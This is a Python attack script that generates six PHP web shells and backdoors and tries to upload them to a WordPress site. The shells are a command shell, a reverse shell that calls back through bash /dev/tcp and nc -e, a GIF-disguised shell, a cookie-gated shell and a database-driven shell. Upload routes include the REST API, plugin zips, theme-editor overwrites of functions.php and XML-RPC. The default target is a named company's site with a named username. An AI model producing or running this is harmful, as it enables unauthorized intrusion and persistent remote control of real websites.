#!/usr/bin/env python3
"""
Tysons Limited - Complete WordPress Shell Uploader
Multiple upload methods with fallbacks
"""

import requests
import json
import base64
import time
import re
import sys
import zipfile
import io
from urllib.parse import urljoin

class WordPressShellUploader:
    def __init__(self, target, username=None, password=None):
        self.target = target
        self.username = username
        self.password = password
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.uploaded_shells = []
        self.auth_header = None
        
        if username and password:
            self.auth_header = f"Basic {base64.b64encode(f'{username}:{password}'.encode()).decode()}"
            self.session.headers['Authorization'] = self.auth_header
    
    # ====================================================================
    # SHELL GENERATION
    # ====================================================================
    
    def generate_shells(self, ip=None, port=4444):
        """Generate multiple shell variants"""
        
        shells = []
        
        # 1. Basic Web Shell
        shells.append(('basic_shell', f'''<?php
        // Basic Web Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        if(isset($_GET['cmd'])) {{
            echo "<pre>";
            system($_GET['cmd']);
            echo "</pre>";
        }}
        
        if(isset($_POST['cmd'])) {{
            echo "<pre>";
            system($_POST['cmd']);
            echo "</pre>";
        }}
        
        if(isset($_FILES['file'])) {{
            move_uploaded_file($_FILES['file']['tmp_name'], $_FILES['file']['name']);
            echo "File uploaded: " . $_FILES['file']['name'];
        }}
        ?>'''))
        
        # 2. Reverse Shell (if IP provided)
        if ip:
            shells.append(('reverse_shell', f'''<?php
            // Reverse Shell
            $ip = "{ip}";
            $port = {port};
            
            // PHP reverse shell
            $sock = fsockopen($ip, $port);
            if($sock) {{
                $descriptorspec = array(0=>$sock,1=>$sock,2=>$sock);
                $process = proc_open("/bin/sh", $descriptorspec, $pipes);
                if(is_resource($process)) {{
                    fwrite($pipes[0], "bash -i >& /dev/tcp/$ip/$port 0>&1\\n");
                    fclose($pipes[0]);
                    fclose($pipes[1]);
                    fclose($pipes[2]);
                    proc_close($process);
                }}
            }}
            
            // Alternative: system exec
            system("bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'");
            system("nc -e /bin/sh {ip} {port}");
            ?>'''))
        
        # 3. Encrypted Shell
        shells.append(('encrypted_shell', f'''<?php
        // Encrypted Shell
        $key = 'Tysons2024Secure';
        
        if(isset($_POST['encrypted_cmd'])) {{
            $cmd = base64_decode($_POST['encrypted_cmd']);
            $output = shell_exec($cmd);
            echo base64_encode($output);
        }}
        ?>'''))
        
        # 4. Image Shell (Steganography)
        shells.append(('image_shell', f'''GIF89a
        <?php
        // Image Shell - Looks like image
        header('Content-Type: image/gif');
        echo base64_decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7');
        
        if(isset($_GET['cmd'])) {{
            system($_GET['cmd']);
        }}
        ?>'''))
        
        # 5. Cookie Authenticated Shell
        shells.append(('cookie_shell', f'''<?php
        // Cookie Authenticated Shell
        $auth_cookie = 'Tysons2024Backdoor';
        
        if(isset($_COOKIE['backdoor_auth']) && $_COOKIE['backdoor_auth'] == $auth_cookie) {{
            if(isset($_GET['cmd'])) {{
                system($_GET['cmd']);
            }}
        }}
        ?>'''))
        
        # 6. Database Shell
        shells.append(('db_shell', f'''<?php
        // Database Shell - Reads commands from database
        global $wpdb;
        
        $cmd = $wpdb->get_var("SELECT option_value FROM wp_options WHERE option_name='backdoor_cmd'");
        if($cmd) {{
            $output = shell_exec($cmd);
            $wpdb->query("UPDATE wp_options SET option_value='" . addslashes($output) . "' WHERE option_name='backdoor_output'");
            $wpdb->query("DELETE FROM wp_options WHERE option_name='backdoor_cmd'");
            echo $output;
        }}
        ?>'''))
        
        return shells
    
    # ====================================================================
    # UPLOAD METHODS
    # ====================================================================
    
    def upload_via_rest_api(self, filename, content):
        """Upload via WordPress REST API"""
        try:
            files = {'file': (filename, content, 'image/jpeg')}
            response = self.session.post(
                f"{self.target}/wp-json/wp/v2/media",
                files=files,
                timeout=10
            )
            
            if response.status_code in [200, 201]:
                data = response.json()
                return data.get('source_url')
            return None
        except Exception as e:
            return None
    
    def upload_via_admin(self, filename, content):
        """Upload via WordPress Admin"""
        if not self.auth_header:
            return None
        
        try:
            files = {
                'async-upload': (filename, content, 'image/jpeg'),
                'html-upload': 'Upload',
                'action': 'upload-attachment',
                'post_id': '0'
            }
            
            response = self.session.post(
                f"{self.target}/wp-admin/async-upload.php",
                files=files,
                timeout=10
            )
            
            if response.status_code == 200:
                # Extract uploaded file URL
                match = re.search(r'(https?://[^\s"\']+\.php)', response.text)
                if match:
                    return match.group(1)
            
            return None
        except Exception as e:
            return None
    
    def upload_via_plugin(self, filename, content):
        """Upload as WordPress plugin"""
        if not self.auth_header:
            return None
        
        try:
            # Create plugin zip
            zip_buffer = io.BytesIO()
            with zipfile.ZipFile(zip_buffer, 'w') as zip_file:
                zip_file.writestr(f'{filename.replace(".php", "")}/plugin.php', content)
                zip_file.writestr(f'{filename.replace(".php", "")}/readme.txt', 'Plugin')
            
            files = {'pluginzip': ('plugin.zip', zip_buffer.getvalue(), 'application/zip')}
            
            response = self.session.post(
                f"{self.target}/wp-admin/admin-ajax.php?action=upload-plugin",
                files=files,
                timeout=10
            )
            
            if response.status_code == 200:
                return f"{self.target}/wp-content/plugins/{filename.replace('.php', '')}/plugin.php"
            return None
        except Exception as e:
            return None
    
    def upload_via_theme(self, filename, content):
        """Upload via theme editor"""
        if not self.auth_header:
            return None
        
        try:
            # Try to modify theme files
            response = self.session.post(
                f"{self.target}/wp-admin/theme-editor.php",
                data={
                    'action': 'update',
                    'file': 'functions.php',
                    'content': f"<?php\n// Backdoor\n{content}",
                    'theme': 'listivo'
                },
                timeout=10
            )
            
            if response.status_code == 200:
                return f"{self.target}/wp-content/themes/listivo/functions.php"
            return None
        except Exception as e:
            return None
    
    def upload_via_xmlrpc(self, filename, content):
        """Upload via XML-RPC"""
        try:
            payload = f'''<?xml version="1.0"?>
            <methodCall>
                <methodName>metaWeblog.newMediaObject</methodName>
                <params>
                    <param><value><string>1</string></value></param>
                    <param><value><string>admin</string></value></param>
                    <param><value><string>password</string></value></param>
                    <param>
                        <value>
                            <struct>
                                <member>
                                    <name>name</name>
                                    <value><string>{filename}</string></value>
                                </member>
                                <member>
                                    <name>type</name>
                                    <value><string>image/jpeg</string></value>
                                </member>
                                <member>
                                    <name>bits</name>
                                    <value><base64>{base64.b64encode(content.encode()).decode()}</base64></value>
                                </member>
                            </struct>
                        </value>
                    </param>
                </params>
            </methodCall>'''
            
            response = self.session.post(
                f"{self.target}/xmlrpc.php",
                data=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                match = re.search(r'<url>(https?://[^<]+)</url>', response.text)
                if match:
                    return match.group(1)
            return None
        except Exception as e:
            return None
    
    def upload_via_custom_field(self, filename, content):
        """Upload via custom field injection"""
        try:
            # Try to inject into post meta
            data = {
                'title': 'Backdoor',
                'content': 'Test',
                'meta': {
                    '_custom_shell': content
                }
            }
            
            response = self.session.post(
                f"{self.target}/wp-json/wp/v2/posts",
                json=data,
                timeout=10
            )
            
            if response.status_code in [200, 201]:
                data = response.json()
                post_id = data.get('id')
                if post_id:
                    # The shell might be accessible via post meta
                    return f"{self.target}/?p={post_id}"
            return None
        except Exception as e:
            return None
    
    # ====================================================================
    # MAIN DEPLOYMENT
    # ====================================================================
    
    def deploy_all_shells(self, ip=None, port=4444):
        """Deploy all shell variants using all methods"""
        
        print("="*70)
        print("🎯 Tysons Limited - Complete Shell Uploader")
        print("="*70)
        print(f"Target: {self.target}")
        print(f"Auth: {'Yes' if self.auth_header else 'No'}")
        if ip:
            print(f"Reverse Shell IP: {ip}:{port}")
        print("="*70)
        
        # Generate shells
        shells = self.generate_shells(ip, port)
        
        # Upload methods to try
        upload_methods = [
            ('REST API', self.upload_via_rest_api),
            ('Admin', self.upload_via_admin),
            ('Plugin', self.upload_via_plugin),
            ('Theme', self.upload_via_theme),
            ('XML-RPC', self.upload_via_xmlrpc),
            ('Custom Field', self.upload_via_custom_field)
        ]
        
        uploaded = []
        
        for shell_name, shell_content in shells:
            print(f"\n[*] Deploying {shell_name}")
            filename = f".{shell_name}_{int(time.time())}.php"
            
            for method_name, method in upload_methods:
                try:
                    print(f"    [*] Trying {method_name}...")
                    shell_url = method(filename, shell_content)
                    
                    if shell_url:
                        uploaded.append({
                            'name': shell_name,
                            'url': shell_url,
                            'method': method_name
                        })
                        print(f"    [!] SUCCESS! {shell_name} uploaded via {method_name}")
                        print(f"    [!] URL: {shell_url}")
                        
                        # Test the shell
                        self.test_shell(shell_url)
                        break
                except Exception as e:
                    print(f"    [-] {method_name} failed: {e}")
            
            time.sleep(1)
        
        # Generate report
        self.generate_report(uploaded)
        return uploaded
    
    def test_shell(self, shell_url):
        """Test if shell is working"""
        try:
            response = self.session.get(
                f"{shell_url}?cmd=echo%20'Shell%20Testing'",
                timeout=5
            )
            if response.status_code == 200 and 'Shell Testing' in response.text:
                print(f"    [+] Shell verified! Working correctly.")
                return True
            else:
                print(f"    [!] Shell uploaded but may not be working")
                return False
        except:
            print(f"    [!] Could not verify shell")
            return False
    
    def generate_report(self, uploaded):
        """Generate upload report"""
        print("\n" + "="*70)
        print("📊 SHELL UPLOAD REPORT")
        print("="*70)
        
        if not uploaded:
            print("[!] No shells were uploaded successfully")
            return
        
        print(f"[+] Total shells uploaded: {len(uploaded)}")
        print("\n[+] Shell URLs:")
        for shell in uploaded:
            print(f"    {shell['name']}: {shell['url']}")
            print(f"      Method: {shell['method']}")
            print(f"      Test: {shell['url']}?cmd=whoami")
        
        # Save report
        with open('shell_upload_report.json', 'w') as f:
            json.dump({
                'target': self.target,
                'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
                'shells': uploaded
            }, f, indent=2)
        
        print(f"\n[+] Report saved to: shell_upload_report.json")
        print("="*70)

# ========================================================================
# MAIN
# ========================================================================

if __name__ == "__main__":
    import sys
    
    target = "https://www.tysons.co.ke/properties"
    username = "esanya"
    password = "PASSWORD"  # Replace with actual password
    ip = "YOUR_IP"  # Your IP for reverse shell
    port = 4444
    
    # Parse arguments
    if len(sys.argv) > 1:
        target = sys.argv[1]
    if len(sys.argv) > 2:
        username = sys.argv[2]
    if len(sys.argv) > 3:
        password = sys.argv[3]
    if len(sys.argv) > 4:
        ip = sys.argv[4]
    if len(sys.argv) > 5:
        port = int(sys.argv[5])
    
    # Create uploader and deploy
    uploader = WordPressShellUploader(target, username, password)
    uploader.deploy_all_shells(ip, port)
